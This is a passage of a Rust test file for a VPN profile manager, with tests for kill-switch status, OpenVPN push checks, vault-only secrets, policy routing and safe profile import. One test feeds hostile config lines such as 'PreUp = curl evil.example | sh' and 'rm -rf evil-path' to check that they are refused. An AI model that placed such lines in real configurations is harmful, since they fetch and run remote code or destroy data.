    let reg = Registry::new(|| 100);
    let r = rig("startup-report");
    r.mgr.report_startup(&reg);
    assert_eq!(reg.state("vpn"), Some(StartupState::Disabled), "nothing enabled");
    let id = import_full(&r, "Office");
    r.mgr.set_settings(&id, full_settings(true), NOW).unwrap();
    r.mgr.set_enabled(&id, true, NOW).unwrap();
    r.mgr.report_startup(&reg);
    assert!(matches!(reg.state("vpn"), Some(StartupState::Starting { .. })), "{:?}", reg.state("vpn"));
    hs(&r, NOW as i64);
    r.mgr.tick(NOW + 1);
    r.mgr.report_startup(&reg);
    assert_eq!(reg.state("vpn"), Some(StartupState::Ready));
    r.sys.st.lock().unwrap().links.clear();
    r.mgr.tick(NOW + 2);
    r.mgr.report_startup(&reg);
    let Some(StartupState::Failed(why)) = reg.state("vpn") else { panic!("{:?}", reg.state("vpn")) };
    assert!(why.contains("Office") && !why.contains("203.0.113.9") && !why.contains(&key(0x11)), "{why}");
    r.mgr.stop_all();
}

#[test]
fn the_firewall_line_names_a_kill_switch_or_a_fail_closed_guard_only_while_it_is_in_place() {
    use iyakki_vpn::profile::{Mode, Settings};
    let r = rig("guard-line");
    let id = import_full(&r, "Office");
    assert_eq!(r.mgr.guard_line(), None, "nothing enabled");
    r.mgr.set_settings(&id, Settings { kill_switch: true, ..Settings::full() }, NOW).unwrap();
    assert_eq!(r.mgr.guard_line(), None, "set but not enabled: no guard yet");
    r.mgr.set_enabled(&id, true, NOW).unwrap();
    let l = r.mgr.guard_line().expect("the guard is in");
    assert!(l.starts_with("VPN kill switch is active (Office)") && l.contains("local network keeps working"), "{l}");
    // the guard stays after the tunnel drops, and so does the line
    hs(&r, NOW as i64);
    r.mgr.tick(NOW + 1);
    r.sys.st.lock().unwrap().links.clear();
    r.mgr.tick(NOW + 2);
    assert!(r.mgr.guard_line().is_some());
    // disabling takes the guard and the line away
    r.mgr.set_enabled(&id, false, NOW + 3).unwrap();
    assert_eq!(r.mgr.guard_line(), None);
    // FULL without the kill switch has no guard to name
    r.mgr.set_settings(&id, Settings { kill_switch: false, ..Settings::full() }, NOW + 4).unwrap();
    r.mgr.set_enabled(&id, true, NOW + 5).unwrap();
    assert_eq!(r.mgr.guard_line(), None);
    assert_eq!(r.mgr.profiles()[0].settings.mode, Mode::Full);
}

#[test]
fn the_guard_line_says_how_many_more_profiles_hold_a_guard() {
    use iyakki_vpn::profile::Settings;
    let r = rig("guard-line2");
    let id = import_full(&r, "Office");
    r.mgr.set_settings(&id, Settings { kill_switch: true, ..Settings::full() }, NOW).unwrap();
    r.mgr.set_enabled(&id, true, NOW).unwrap();
    let mut rows = r.mgr.rows();
    let mut second = rows[0].clone();
    second.profile.name = "Lab".into();
    rows.push(second);
    let l = crate::vpn_mgr::guard_line_of(&rows).unwrap();
    assert!(l.contains("(Office and 1 more)"), "{l}");
}

// ------------------------------------------------------------------ OpenVPN (F-VPN-06)

const OVPN_TEXT: &str = "client\ndev tun\nproto udp\nremote vpn.example.com 1194\nnobind\nremote-cert-tls server\n<ca>\n-----BEGIN CERTIFICATE-----\nFAKECA\n-----END CERTIFICATE-----\n</ca>\n<key>\n-----BEGIN PRIVATE KEY-----\nFAKE-KEY-CANARY\n-----END PRIVATE KEY-----\n</key>\n";

fn ovpn_rig(tag: &str, lines: &[&str]) -> (Rig, Arc<crate::vpn_openvpn::fakes::ScriptLauncher>) {
    let r = rig(tag);
    let l = Arc::new(crate::vpn_openvpn::fakes::ScriptLauncher::new(lines));
    let audit: AuditFn = Arc::new(|_, _| {});
    let mgr = Arc::new(Manager::new(&r.dir, r.vault.clone(), r.sys.clone(), audit).with_openvpn(l.clone()));
    (Rig { mgr, ..r }, l)
}

#[test]
fn an_openvpn_profile_connects_through_the_checked_pushed_settings_and_disable_undoes_all_of_it() {
    use crate::vpn_openvpn::fakes::{PUSH, UP};
    let (r, l) = ovpn_rig("ovpn-up", &["OpenVPN starting", PUSH, UP]);
    let id = r.mgr.import("Home", OVPN_TEXT.as_bytes()).unwrap().profile.id;
    r.mgr.set_enabled(&id, true, NOW).unwrap();
    {
        let s = r.sys.st.lock().unwrap();
        assert!(s.routes.contains(&"203.0.113.9/32 via 192.168.1.1 dev eth0".to_string()), "the server stays reachable: {:?}", s.routes);
        assert!(s.routes.contains(&format!("0.0.0.0/1 dev {IFNAME}")) && s.routes.contains(&format!("128.0.0.0/1 dev {IFNAME}")), "{:?}", s.routes);
        assert!(s.resolv.as_deref().unwrap().contains("nameserver 10.8.0.1"));
    }
    {
        let c = l.configs.lock().unwrap();
        assert_eq!(c.len(), 1);
        assert_eq!(c[0].1, IFNAME);
        assert!(c[0].0.contains("FAKE-KEY-CANARY"), "the secret block reaches the program (only through its private file)");
    }
    assert!(!r.sys.calls().join("|").contains("FAKE-KEY-CANARY"), "no secret in any command");
    // the program makes the tunnel interface itself: the stand-in does it here
    r.sys.st.lock().unwrap().links.insert(IFNAME.to_string());
    r.mgr.tick(NOW + 5);
    assert!(matches!(r.mgr.status(&id).state, State::Connected { .. }), "{:?}", r.mgr.status(&id));
    r.mgr.set_enabled(&id, false, NOW + 10).unwrap();
    assert!(*l.stopped.lock().unwrap(), "the program is stopped first");
    assert!(r.sys.clean(), "{:?}", r.sys.calls());
}

#[test]
fn a_refused_login_stops_the_program_undoes_everything_and_is_not_retried() {
    let (r, l) = ovpn_rig("ovpn-auth", &["AUTH: Received control message: AUTH_FAILED"]);
    let id = r.mgr.import("Home", OVPN_TEXT.as_bytes()).unwrap().profile.id;
    r.mgr.set_enabled(&id, true, NOW).unwrap();
    let st = r.mgr.status(&id);
    assert!(st.needs_you && st.retry_at.is_none() && st.error.as_deref().unwrap().contains("user name or password"), "{st:?}");
    assert!(*l.stopped.lock().unwrap());
    assert!(r.sys.clean());
}

#[test]
fn a_hostile_push_is_refused_before_anything_is_changed() {
    let push = "PUSH: Received control message: 'PUSH_REPLY,ifconfig 10.8.0.6 255.255.255.0,route 10.43.0.0 255.255.0.0'";
    let (r, _l) = ovpn_rig("ovpn-bad", &[push, crate::vpn_openvpn::fakes::UP]);
    let id = r.mgr.import("Home", OVPN_TEXT.as_bytes()).unwrap().profile.id;
    r.mgr.set_enabled(&id, true, NOW).unwrap();
    let st = r.mgr.status(&id);
    assert!(st.needs_you && st.error.is_some(), "a route into the cluster network is refused: {st:?}");
    assert!(r.sys.clean());
}

#[test]
fn when_the_program_ends_the_pieces_go_and_a_retry_is_planned() {
    use crate::vpn_openvpn::fakes::{PUSH, UP};
    let (r, l) = ovpn_rig("ovpn-drop", &[PUSH, UP]);
    let id = r.mgr.import("Home", OVPN_TEXT.as_bytes()).unwrap().profile.id;
    r.mgr.set_enabled(&id, true, NOW).unwrap();
    r.sys.st.lock().unwrap().links.insert(IFNAME.to_string());
    *l.stopped.lock().unwrap() = true; // the program died
    r.mgr.tick(NOW + 20);
    let st = r.mgr.status(&id);
    assert!(st.error.as_deref().unwrap().contains("program ended") && st.retry_at.is_some(), "{st:?}");
    assert!(r.sys.clean());
}

#[test]
fn a_missing_program_is_said_in_plain_words_and_nothing_changes() {
    let (r, _) = {
        let r = rig("ovpn-none");
        let mut l = crate::vpn_openvpn::fakes::ScriptLauncher::new(&[]);
        l.present = false;
        let audit: AuditFn = Arc::new(|_, _| {});
        let mgr = Arc::new(Manager::new(&r.dir, r.vault.clone(), r.sys.clone(), audit).with_openvpn(Arc::new(l)));
        (Rig { mgr, ..r }, ())
    };
    let id = r.mgr.import("Home", OVPN_TEXT.as_bytes()).unwrap().profile.id;
    assert!(r.mgr.set_enabled(&id, true, NOW).unwrap_err().contains("not downloaded"));
    assert!(!r.mgr.is_enabled(&id) && r.sys.clean());
}

#[test]
fn a_profile_that_asks_for_a_login_gets_it_from_the_vault_only_and_not_before() {
    use crate::vpn_openvpn::fakes::{PUSH, UP};
    let (r, l) = ovpn_rig("ovpn-cred", &[PUSH, UP]);
    let text = format!("{OVPN_TEXT}auth-user-pass\n");
    let id = r.mgr.import("Work", text.as_bytes()).unwrap().profile.id;
    assert!(!r.mgr.has_credentials(&id));
    r.mgr.set_enabled(&id, true, NOW).unwrap();
    let st = r.mgr.status(&id);
    assert!(st.needs_you && st.error.as_deref().unwrap().contains("user name and password"), "{st:?}");
    assert!(l.configs.lock().unwrap().is_empty(), "the program was not started");
    assert!(r.mgr.set_credentials(&id, "amy", "line\nbreak").is_err() && r.mgr.set_credentials(&id, "", "x").is_err());
    r.mgr.set_credentials(&id, "amy", "pa55word-CANARY").unwrap();
    r.mgr.retry(&id, NOW + 1);
    assert!(l.configs.lock().unwrap()[0].0.contains("pa55word-CANARY"), "the program gets it in its private config");
    let all = format!("{:?}{:?}", r.mgr.status(&id), r.sys.calls());
    assert!(!all.contains("pa55word-CANARY"), "never in the status or a command");
    assert!(!std::fs::read_to_string(r.dir.join("profiles.json")).unwrap().contains("pa55word-CANARY"));
    // a WireGuard profile does not take one
    let wg = import_full(&r, "Office");
    assert!(r.mgr.set_credentials(&wg, "a", "b").is_err());
    r.mgr.remove(&id).unwrap();
    assert!(!r.mgr.has_credentials(&id), "removed with the profile");
}

#[test]
fn chosen_accounts_are_sent_through_the_tunnel_by_policy_and_it_is_taken_out_with_the_tunnel() {
    let r = rig("policy-uids");
    let id = import_full(&r, "Office");
    let mut s = Settings::hybrid(FilterSet::parse("198.51.100.0/24").unwrap());
    s.policy_uids = vec![1001, 1002];
    r.mgr.set_settings(&id, s, NOW).unwrap();
    r.mgr.set_enabled(&id, true, NOW).unwrap();
    {
        let st = r.sys.st.lock().unwrap();
        let (nft, add) = st.policy.clone().expect("the policy is in place");
        assert!(nft.contains("meta skuid { 1001, 1002 }") && nft.contains("198.51.100.0/24"), "{nft}");
        assert!(nft.contains("203.0.113.9/32"), "the VPN server is always left out: {nft}");
        assert!(!add.is_empty());
    }
    let c = r.sys.calls();
    assert!(c.iter().position(|x| x.contains("policy install")).unwrap() > c.iter().position(|x| x.contains("198.51.100.0/24")).unwrap(), "after the routes: {c:?}");
    r.mgr.set_enabled(&id, false, NOW + 1).unwrap();
    assert!(r.sys.st.lock().unwrap().policy.is_none() && r.sys.clean());
}

#[test]
fn accounts_by_policy_are_refused_in_full_mode_for_account_zero_and_too_many() {
    let r = rig("policy-uids-bad");
    let id = import_full(&r, "Office");
    let mut s = Settings::hybrid(FilterSet::parse("198.51.100.0/24").unwrap());
    s.policy_uids = vec![0];
    assert!(r.mgr.set_settings(&id, s.clone(), NOW).unwrap_err().contains("administrator"));
    s.policy_uids = (1000..1040).collect();
    assert!(r.mgr.set_settings(&id, s, NOW).is_err());
    let mut f = Settings::full();
    f.policy_uids = vec![1001];
    assert!(r.mgr.set_settings(&id, f, NOW).is_err());
}

#[test]
fn a_failed_policy_install_stops_a_fail_closed_connect_and_leaves_nothing() {
    let r = rig("policy-fail");
    let id = import_full(&r, "Office");
    let mut s = Settings::hybrid(FilterSet::parse("198.51.100.0/24").unwrap());
    s.policy_uids = vec![1001];
    r.mgr.set_settings(&id, s, NOW).unwrap();
    r.sys.st.lock().unwrap().fail_on.push("policy install".into());
    r.mgr.set_enabled(&id, true, NOW).unwrap();
    assert!(r.mgr.status(&id).error.is_some_and(|e| e.contains("policy routing")), "{:?}", r.mgr.status(&id));
    assert!(r.sys.st.lock().unwrap().policy.is_none());
}

#[test]
fn roaming_to_another_network_and_a_resume_from_sleep_build_the_tunnel_again() {
    let r = rig("roam");
    let id = import_full(&r, "Office");
    r.mgr.set_enabled(&id, true, NOW).unwrap();
    hs(&r, NOW as i64);
    let before = r.sys.calls().iter().filter(|c| c.contains("wg configure") || c.contains("wg_configure")).count();
    r.mgr.tick(NOW + 5);
    assert_eq!(r.sys.calls().iter().filter(|c| c.contains("wg configure") || c.contains("wg_configure")).count(), before, "no change, no rebuild");
    // the default route moves to another interface
    r.sys.st.lock().unwrap().net.physical_if = "wlan9".into();
    hs(&r, (NOW + 10) as i64);
    r.mgr.tick(NOW + 10);
    assert!(r.log.lock().unwrap().iter().any(|l| l.starts_with("vpn.roam")), "{:?}", r.log.lock().unwrap());
    // a heartbeat far later than the last one is a resume
    hs(&r, (NOW + 1000) as i64);
    r.mgr.tick(NOW + 1000);
    assert!(r.log.lock().unwrap().iter().any(|l| l.starts_with("vpn.resume")), "{:?}", r.log.lock().unwrap());
    r.mgr.set_enabled(&id, false, NOW + 1001).unwrap();
    assert!(r.sys.clean());
}

#[test]
fn a_roam_through_a_moment_with_no_uplink_builds_the_tunnel_again_even_on_the_same_interface_and_gateway() {
    let r = rig("roam-empty");
    let id = import_full(&r, "Office");
    r.mgr.set_enabled(&id, true, NOW).unwrap();
    hs(&r, NOW as i64);
    r.mgr.tick(NOW + 5);
    assert!(!r.log.lock().unwrap().iter().any(|l| l.starts_with("vpn.roam")));
    // the uplink goes away entirely (an empty interface name): nothing is rebuilt while it is gone
    let was = r.sys.st.lock().unwrap().net.physical_if.clone();
    r.sys.st.lock().unwrap().net.physical_if = String::new();
    hs(&r, (NOW + 10) as i64);
    r.mgr.tick(NOW + 10);
    assert!(!r.log.lock().unwrap().iter().any(|l| l.starts_with("vpn.roam")), "no uplink: no rebuild yet");
    // the very same interface and gateway are back: the tunnel is built again, as for a roam
    r.sys.st.lock().unwrap().net.physical_if = was;
    hs(&r, (NOW + 15) as i64);
    r.mgr.tick(NOW + 15);
    assert_eq!(r.log.lock().unwrap().iter().filter(|l| l.starts_with("vpn.roam")).count(), 1, "{:?}", r.log.lock().unwrap());
    // and once only
    hs(&r, (NOW + 20) as i64);
    r.mgr.tick(NOW + 20);
    assert_eq!(r.log.lock().unwrap().iter().filter(|l| l.starts_with("vpn.roam")).count(), 1);
    r.mgr.set_enabled(&id, false, NOW + 21).unwrap();
    assert!(r.sys.clean());
}

#[test]
fn vpn08_name_and_url_rules_put_policy_routing_in_place_for_the_marked_sockets_of_the_core_and_it_goes_with_the_tunnel() {
    let r = rig("policy-app-sockets");
    let id = import_full(&r, "Office");
    // address rules only: no account, no application sockets, so no policy
    r.mgr.set_settings(&id, Settings::hybrid(FilterSet::parse("198.51.100.0/24").unwrap()), NOW).unwrap();
    r.mgr.set_enabled(&id, true, NOW).unwrap();
    assert!(r.sys.st.lock().unwrap().policy.is_none());
    r.mgr.set_enabled(&id, false, NOW + 1).unwrap();
    // a URL rule is judged where IYAKKI sees the URL: the sockets of those fetches carry the mark, so the rule and the table are needed
    r.mgr.set_settings(&id, Settings::hybrid(FilterSet::parse("https://wiki.corp.example/app").unwrap()), NOW + 2).unwrap();
    r.mgr.set_enabled(&id, true, NOW + 2).unwrap();
    {
        let st = r.sys.st.lock().unwrap();
        let (_, add) = st.policy.clone().expect("the policy is in place for the marked sockets");
        assert!(add.iter().any(|a| a.contains(&"fwmark".to_string())));
    }
    r.mgr.set_enabled(&id, false, NOW + 3).unwrap();
    assert!(r.sys.st.lock().unwrap().policy.is_none() && r.sys.clean());
}

#[test]
fn vpn08_an_openvpn_profile_with_domain_rules_gets_the_forwarder_capture_and_policy_like_wireguard_and_undoes_them() {
    use crate::vpn_openvpn::fakes::{PUSH, UP};
    let (r, _l) = ovpn_rig("ovpn-hybrid", &[PUSH, UP]);
    let id = r.mgr.import("Home", OVPN_TEXT.as_bytes()).unwrap().profile.id;
    r.mgr.set_settings(&id, Settings::hybrid(FilterSet::parse("*.corp.example.com\n10.8.0.0/24").unwrap()), NOW).unwrap();
    r.mgr.set_enabled(&id, true, NOW).unwrap();
    {
        let s = r.sys.st.lock().unwrap();
        assert!(s.capture.is_some(), "the machine's DNS goes to the forwarder for the names of the rules");
        assert!(s.policy.is_some(), "the marked sockets of the core have their rule and table");
        assert_eq!(s.resolv.as_deref(), Some("nameserver 192.168.1.1\n"), "the system DNS is untouched in HYBRID");
        assert!(s.routes.contains(&format!("10.8.0.0/24 dev {IFNAME}")), "{:?}", s.routes);
        assert!(!s.routes.iter().any(|x| x.starts_with("0.0.0.0/1")), "the pushed default route is not taken in HYBRID: {:?}", s.routes);
    }
    let st = r.mgr.status(&id);
    assert!(!st.warnings.iter().any(|w| w.contains("not used for OpenVPN")), "{st:?}");
    r.mgr.set_enabled(&id, false, NOW + 10).unwrap();
    assert!(r.sys.st.lock().unwrap().capture.is_none() && r.sys.st.lock().unwrap().policy.is_none());
    assert!(r.sys.clean(), "{:?}", r.sys.calls());
}

#[test]
fn vpn08_an_openvpn_profile_with_domain_rules_fails_closed_when_the_capture_cannot_be_installed() {
    use crate::vpn_openvpn::fakes::{PUSH, UP};
    let (r, l) = ovpn_rig("ovpn-hybrid-fc", &[PUSH, UP]);
    let id = r.mgr.import("Home", OVPN_TEXT.as_bytes()).unwrap().profile.id;
    r.mgr.set_settings(&id, Settings::hybrid(FilterSet::parse("*.corp.example.com").unwrap()), NOW).unwrap();
    r.sys.fail("capture install");
    r.mgr.set_enabled(&id, true, NOW).unwrap();
    let st = r.mgr.status(&id);
    assert!(st.error.as_deref().unwrap().contains("capture"), "{st:?}");
    assert!(*l.stopped.lock().unwrap(), "the program is stopped");
}

#[test]
fn a_profile_keeps_a_short_log_of_what_happened_to_it_and_no_key_is_in_it() {
    let r = rig("connlog");
    let id = import_full(&r, "Office");
    assert!(r.mgr.log(&id).is_empty(), "no lines before anything happened");
    r.sys.st.lock().unwrap().no_network = true;
    r.mgr.set_enabled(&id, true, NOW).unwrap();
    r.sys.st.lock().unwrap().no_network = false;
    r.mgr.tick(NOW + 5000);
    let log = r.mgr.log(&id);
    assert!(log.iter().any(|l| l.contains("Switched on")), "{log:?}");
    assert!(log.iter().any(|l| l.contains("network")), "the failure is in the log in words: {log:?}");
    assert!(log.iter().any(|l| l.contains("Connecting")), "{log:?}");
    let all = format!("{log:?}");
    for k in [key(0x11), key(0x22), key(0x33)] {
        assert!(!all.contains(&k), "a key leaked into the log");
    }
    assert!(!all.contains("203.0.113.9"), "the server's address is not in the log");
    assert!(r.mgr.log("nothing").is_empty());
}

// ---- KI-3971: the core opens the profile file itself, inside the person's own folder ---------------------------------------------------

/// A manager whose own folder is a fresh temporary folder (the profile files are written there).
fn rig_home(tag: &str) -> (Rig, std::path::PathBuf) {
    let mut r = rig(tag);
    let home = r.dir.join("home");
    std::fs::create_dir_all(home.join("Documents")).unwrap();
    let m = Arc::try_unwrap(r.mgr).ok().expect("one owner").with_home(&home);
    r.mgr = Arc::new(m);
    (r, home)
}

#[test]
fn a_profile_file_in_the_persons_folder_is_imported_by_the_core_and_its_keys_go_to_the_vault_only() {
    let (r, home) = rig_home("file-ok");
    let p = home.join("Documents/office.conf");
    std::fs::write(&p, conf("0.0.0.0/0, ::/0", "vpn.example.com:51820")).unwrap();
    let imp = r.mgr.import_file("Office", p.to_str().unwrap()).unwrap();
    assert_eq!((imp.profile.name.as_str(), r.mgr.rows().len()), ("Office", 1));
    let names = r.vault.names().unwrap();
    assert!(names.contains(&format!("vpn.{}.key", imp.profile.id)), "the private key is in the vault: {names:?}");
    // no key anywhere a log, the audit, the rows or the profile list could carry it
    let list = std::fs::read_to_string(r.dir.join("profiles.json")).unwrap();
    let all = format!("{list}{:?}{:?}{:?}", r.log.lock().unwrap(), r.mgr.rows(), imp.warnings);
    for k in [key(0x11), key(0x33)] {
        assert!(!all.contains(&k), "a key leaked");
    }
    assert!(r.log.lock().unwrap().iter().any(|l| l.starts_with("vpn.import Office")), "the import is audited by name");
    assert!(!r.mgr.is_enabled(&imp.profile.id), "it starts disabled");
}

#[test]
fn a_profile_file_outside_the_persons_folder_a_link_out_of_it_a_folder_and_a_huge_file_are_refused() {
    let (r, home) = rig_home("file-bad");
    let outside = r.dir.join("elsewhere.conf");
    std::fs::write(&outside, conf("0.0.0.0/0", "vpn.example.com:51820")).unwrap();
    let e = r.mgr.import_file("X", outside.to_str().unwrap()).unwrap_err();
    assert!(e.contains("inside your own folder") && !e.contains(&key(0x11)), "{e}");
    // a link inside the folder that points out of it
    let link = home.join("Documents/link.conf");
    std::os::unix::fs::symlink(&outside, &link).unwrap();
    assert!(r.mgr.import_file("X", link.to_str().unwrap()).unwrap_err().contains("inside your own folder"));
    // a `..` that leaves the folder
    let dotted = format!("{}/Documents/../../elsewhere.conf", home.display());
    assert!(r.mgr.import_file("X", &dotted).unwrap_err().contains("inside your own folder"));
    // a folder, a missing file, an empty path
    assert!(r.mgr.import_file("X", home.join("Documents").to_str().unwrap()).unwrap_err().contains("not a profile file"));
    assert!(r.mgr.import_file("X", home.join("nope.conf").to_str().unwrap()).unwrap_err().contains("cannot be read"));
    assert!(r.mgr.import_file("X", "  ").unwrap_err().contains("Choose the profile file"));
    // too large: refused by its size before anything is read into a profile
    let big = home.join("Documents/huge.conf");
    std::fs::write(&big, vec![b'#'; crate::vpn_mgr::MAX_PROFILE_BYTES + 1]).unwrap();
    assert!(r.mgr.import_file("X", big.to_str().unwrap()).unwrap_err().contains("not a profile file"));
    // pasted bytes are limited the same way
    assert!(r.mgr.import("X", &vec![b'#'; crate::vpn_mgr::MAX_PROFILE_BYTES + 1]).unwrap_err().contains("too large"));
    assert!(r.mgr.profiles().is_empty() && r.vault.names().unwrap().is_empty() && !r.dir.join("profiles.json").exists(), "nothing was kept");
}

#[test]
fn a_file_with_a_script_line_or_an_unknown_line_is_refused_in_words_that_quote_nothing_from_it() {
    let (r, home) = rig_home("file-script");
    for (line, word) in [("PostUp = /bin/sh -c evil-command", "PostUp"), ("PreUp = curl evil.example | sh", "PreUp"), ("PostDown = rm -rf evil-path", "PostDown"), ("PreDown = evil-command", "PreDown"), ("Frobnicate = evil-value", "Frobnicate")] {
        let bad = conf("0.0.0.0/0", "vpn.example.com:51820").replace("[Peer]", &format!("{line}\n[Peer]"));
        let p = home.join("Documents/bad.conf");
        std::fs::write(&p, bad).unwrap();
        let e = r.mgr.import_file("Bad", p.to_str().unwrap()).unwrap_err();
        assert!(e.contains(word), "the refusal names the line: {e}");
        assert!(!e.contains("evil") && !e.contains(&key(0x11)), "and quotes no value of it: {e}");
        // the same line in the [Interface] section
        let bad = conf("0.0.0.0/0", "vpn.example.com:51820").replace("Address =", &format!("{line}\nAddress ="));
        std::fs::write(&p, bad).unwrap();
        let e = r.mgr.import_file("Bad", p.to_str().unwrap()).unwrap_err();
        assert!(e.contains(word) && !e.contains("evil"), "{e}");
    }
    assert!(r.mgr.profiles().is_empty() && r.vault.names().unwrap().is_empty(), "a refused file leaves no profile and no vault entry");
    assert!(!r.log.lock().unwrap().iter().any(|l| l.contains("evil") || l.contains(&key(0x11))), "{:?}", r.log.lock().unwrap());
}

#[test]
fn a_manager_with_no_folder_of_the_person_takes_no_file() {
    let r = rig("file-nohome");
    let p = r.dir.join("a.conf");
    std::fs::write(&p, conf("0.0.0.0/0", "vpn.example.com:51820")).unwrap();
    assert!(r.mgr.import_file("X", p.to_str().unwrap()).unwrap_err().contains("no folder of yours"));
}

// ---- tonight: the .ovpn of a home router, imported through the page's route (file inside the person's folder) --------------------------

/// A sanitised, realistic client file of a home router (OpenWrt, Asuswrt or Fritz style): inline blocks, tls-crypt, a login, all traffic through the tunnel.
/// Every key and certificate below is FAKE text of the right shape.
const ROUTER_OVPN: &str = "# exported by the router\nclient\ndev tun\nproto udp\nremote home-router.example.net 1194\nresolv-retry infinite\nnobind\npersist-key\npersist-tun\nremote-cert-tls server\nauth SHA256\ncipher AES-256-GCM\ndata-ciphers AES-256-GCM:AES-128-GCM\nverb 3\nkey-direction 1\nauth-user-pass\nredirect-gateway def1\ndhcp-option DNS 192.168.1.1\nping 15\nping-restart 60\n<ca>\n-----BEGIN CERTIFICATE-----\nMIIBfakeCAfakeCAfakeCAfakeCAfakeCAfakeCAfakeCAfakeCAfakeCAfakeCAfake\nCAfakeCAfakeCAfakeCAfakeCAfake==\n-----END CERTIFICATE-----\n</ca>\n<cert>\n-----BEGIN CERTIFICATE-----\nMIIBfakeCLIENTfakeCLIENTfakeCLIENTfakeCLIENTfakeCLIENTfakeCLIENT==\n-----END CERTIFICATE-----\n</cert>\n<key>\n-----BEGIN PRIVATE KEY-----\nMIIEfakePRIVATEKEYfakePRIVATEKEYfakePRIVATEKEYfakePRIVATEKEY==\n-----END PRIVATE KEY-----\n</key>\n<tls-crypt>\n-----BEGIN OpenVPN Static key V1-----\n0123456789abcdef0123456789abcdef\nfedcba9876543210fedcba9876543210\n-----END OpenVPN Static key V1-----\n</tls-crypt>\n";

#[test]
fn a_router_ovpn_with_inline_blocks_tls_crypt_and_a_login_imports_with_every_secret_in_the_vault_only() {
    let (r, home) = rig_home("router-ovpn");
    let p = home.join("Documents/router.ovpn");
    std::fs::write(&p, ROUTER_OVPN).unwrap();
    let imp = r.mgr.import_file("Home", p.to_str().unwrap()).expect("a realistic router file imports");
    let id = imp.profile.id.clone();
    assert_eq!(imp.profile.kind().as_str(), "openvpn");
    let names = r.vault.names().unwrap();
    for b in ["key", "tls-crypt"] {
        assert!(names.contains(&format!("vpn.{id}.blk.{b}")), "the {b} block is in the vault: {names:?}");
    }
    // the private key and the static key are nowhere else: not in the profile list, the rows, the warnings, the audit
    let list = std::fs::read_to_string(r.dir.join("profiles.json")).unwrap();
    let all = format!("{list}{:?}{:?}{:?}", r.log.lock().unwrap(), r.mgr.rows(), imp.warnings);
    for secret in ["MIIEfakePRIVATEKEY", "0123456789abcdef", "BEGIN PRIVATE KEY", "Static key"] {
        assert!(!all.contains(secret), "{secret} leaked");
    }
    // it asks for the login once and holds none yet; the login then goes to the vault only
    assert!(!r.mgr.has_credentials(&id));
    r.mgr.set_credentials(&id, "ann", "hunter2-canary").unwrap();
    assert!(r.mgr.has_credentials(&id));
    let after = format!("{}{:?}{:?}", std::fs::read_to_string(r.dir.join("profiles.json")).unwrap(), r.log.lock().unwrap(), r.mgr.rows());
    assert!(!after.contains("hunter2-canary") && !after.contains("ann\u{0}"), "the password is in the vault only");
    assert!(r.vault.names().unwrap().iter().any(|n| n.contains("cred") || n.contains("login") || n.contains("auth")), "a vault entry holds the login: {:?}", r.vault.names().unwrap());
}

#[test]
fn a_router_ovpn_with_a_program_a_script_a_plugin_or_compression_is_refused_in_plain_words() {
    let (r, home) = rig_home("router-ovpn-bad");
    let p = home.join("Documents/bad.ovpn");
    for (line, word) in [("up /etc/openvpn/up.sh", "up"), ("down /etc/openvpn/down.sh", "down"), ("script-security 2", "script-security"), ("plugin /usr/lib/openvpn-plugin-auth-pam.so", "plugin"), ("route-up /bin/true", "route-up"), ("comp-lzo adaptive", "comp-lzo"), ("compress lz4-v2", "compress"), ("management 127.0.0.1 7505", "management"), ("ca /etc/openvpn/ca.crt", "ca"), ("auth-user-pass /etc/openvpn/pass.txt", "auth-user-pass")] {
        std::fs::write(&p, ROUTER_OVPN.replace("client\n", &format!("client\n{line}\n"))).unwrap();
        let e = r.mgr.import_file("Bad", p.to_str().unwrap()).unwrap_err();
        assert!(e.contains(word), "{line}: {e}");
        assert!(!e.contains("/etc/") && !e.contains("MIIEfake"), "no value of the file is quoted: {e}");
    }
    assert!(r.mgr.profiles().is_empty() && r.vault.names().unwrap().is_empty());
}

#[test]
fn an_openvpn_tunnel_shows_the_bytes_the_interface_counted_and_nothing_before_it_is_up() {
    use crate::vpn_openvpn::fakes::{PUSH, UP};
    let (r, _l) = ovpn_rig("ovpn-bytes", &["OpenVPN starting", PUSH, UP]);
    let id = r.mgr.import("Home", OVPN_TEXT.as_bytes()).unwrap().profile.id;
    r.mgr.set_enabled(&id, true, NOW).unwrap();
    r.sys.st.lock().unwrap().links.insert(IFNAME.to_string());
    r.mgr.tick(NOW + 5);
    assert!(matches!(r.mgr.status(&id).state, State::Connected { .. }));
    assert_eq!((r.mgr.status(&id).rx, r.mgr.status(&id).tx), (0, 0), "no counters yet");
    r.sys.st.lock().unwrap().link_bytes = Some((123_456, 7_890));
    r.mgr.tick(NOW + 10);
    assert_eq!((r.mgr.status(&id).rx, r.mgr.status(&id).tx), (123_456, 7_890));
}

// ---- the route of the server is idempotent and every stop path takes away what it put (2026-12-05: `could not add the route 187.13.246.2/32 ... File exists`) --------

const SERVER_ROUTE: &str = "203.0.113.9/32 via 192.168.1.1 dev eth0";

#[test]
fn a_server_route_left_behind_does_not_stop_the_next_connect_from_working_the_first_time() {
    use crate::vpn_openvpn::fakes::{PUSH, UP};
    let (r, _l) = ovpn_rig("ovpn-stale", &[PUSH, UP]);
    // an earlier attempt, a crashed agent or a hand-typed command left the route of the server in the kernel
    r.sys.st.lock().unwrap().routes.insert(SERVER_ROUTE.to_string());
    let id = r.mgr.import("Home", OVPN_TEXT.as_bytes()).unwrap().profile.id;
    r.mgr.set_enabled(&id, true, NOW).unwrap();
    let st = r.mgr.status(&id);
    assert!(st.error.is_none() && st.retry_at.is_none(), "connected on the first try, no `File exists`: {st:?}");
    assert_eq!(st.attempts, 1, "{st:?}");
    let s = r.sys.st.lock().unwrap();
    assert!(s.routes.contains(SERVER_ROUTE) && s.routes.contains(&format!("0.0.0.0/1 dev {IFNAME}")) && s.routes.contains(&format!("128.0.0.0/1 dev {IFNAME}")), "{:?}", s.routes);
    assert_eq!(s.routes.iter().filter(|x| x.starts_with("203.0.113.9/32")).count(), 1, "one route for the server: {:?}", s.routes);
}

#[test]
fn a_route_that_the_client_reports_as_failed_after_the_kernel_took_it_is_removed_again() {
    use crate::vpn_openvpn::fakes::{PUSH, UP};
    let (r, _l) = ovpn_rig("ovpn-partial", &[PUSH, UP]);
    r.sys.fail_after("route replace 203.0.113.9/32");
    let id = r.mgr.import("Home", OVPN_TEXT.as_bytes()).unwrap().profile.id;
    r.mgr.set_enabled(&id, true, NOW).unwrap();
    let st = r.mgr.status(&id);
    assert!(st.error.as_deref().unwrap().contains("could not add the route"), "{st:?}");
    assert!(r.sys.clean(), "the route the kernel took is not left behind: {:?}", r.sys.st.lock().unwrap().routes);
    // the next attempt (the person pressed Retry) works on the first try
